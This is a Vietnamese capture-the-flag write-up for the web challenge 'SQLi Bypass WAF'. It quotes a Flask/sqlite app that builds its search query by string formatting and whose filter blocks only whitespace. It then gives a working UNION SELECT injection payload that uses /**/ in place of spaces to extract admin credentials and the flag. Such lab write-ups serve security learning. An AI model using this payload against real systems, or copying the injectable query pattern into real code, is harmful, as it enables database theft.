---
title: "UIT Wanna Freshman 2026 — SQLi Bypass WAF"
date: 2026-12-14
draft: false
categories: ["CTF Writeups"]
tags: ["web", "wanna-freshman-2026"]
series: ["UIT Wanna Freshman 2026"]
math: false
toc: true
description: "Mục tiêu của bài này là lấy flag nằm trong cột FLAG của admin trong bảng users."
---
## Challenge

| Field | Details |
| :--- | :--- |
| **Name** | `SQLi Bypass WAF` |
| **Category** | `Web` |
| **Author** | `Winky` |
| **Competitions** | `UIT Wanna Freshman 2026` |
| **Target** | `http://45.122.249.68:10390/` |
| **Stack** | `Flask app + sqlite` |
| **Date Solved** | `14/12/2026` |

## Goal

```python
def get_flag() -> str:
    if os.path.exists(FLAG_FILE):
        content = open(FLAG_FILE, "r").read().strip()
        if content:
            return content
    return os.getenv("FLAG", "W1{local_dev_placeholder_flag}")
...
cur.execute(
        "INSERT INTO users VALUES (1, 'admin', 'S3cr3tP@ss!', ?)",
        (get_flag(),),
    )
```

Mục tiêu của bài này là lấy flag nằm trong cột FLAG của admin trong bảng `users`.

## First look

```python
@app.route("/")
def index():
    return run_search("")


@app.route("/search")
def search():
    q = request.args.get("title", "")
    return run_search(q)
```

Ứng dụng chỉ có 2 route là `/index` và `/search`, tại route `/search` nhận vào một param `q` và thực hiện hàm run_search(q).

```python
def run_search(q):
    if waf_block(q):
        return render_template_string(
            PAGE, q=q, blocked=True, error=None, results=None, images=IMAGE_BY_TITLE
        ), 403

    sql = "SELECT id, title, genre, synopsis FROM anime WHERE title LIKE '%{}%'".format(q)

    conn = sqlite3.connect(DB_PATH)
    cur = conn.cursor()
    try:
        cur.execute(sql)
        rows = cur.fetchall()
        err = None
    except sqlite3.Error as e:
        rows = []
        err = str(e)
    conn.close()

    return render_template_string(
        PAGE, q=q, blocked=False, error=err,
        results=(rows if err is None else None), images=IMAGE_BY_TITLE
    )
```

Quan sát hàm `run_search` ta dễ dàng nhận thấy ứng dụng dính lõi SQL injection khi nối trực tiếp `q` vào câu truy vấn. Mặc dù đầu vào có đi qua hàm `waf_block` nhưng lại filter cực kì lỏng lẻo.

```
BLOCKED_WS = [" ", "\n", "\r", "\f", "\v"]


def waf_block(q: str) -> bool:
    return any(ch in q for ch in BLOCKED_WS)
```

## Exploit 

Số lượng cột trong 2 bảng là như nhau nên ta có thể sử dụng câu truy vấn sau, thay khoảng trắng bằng /**/
```sql
'union/**/select/**/id,username,password,flag/**/from/**/users--
```

![alt text](image.png)

## Flag
W1{i_miss_kaori}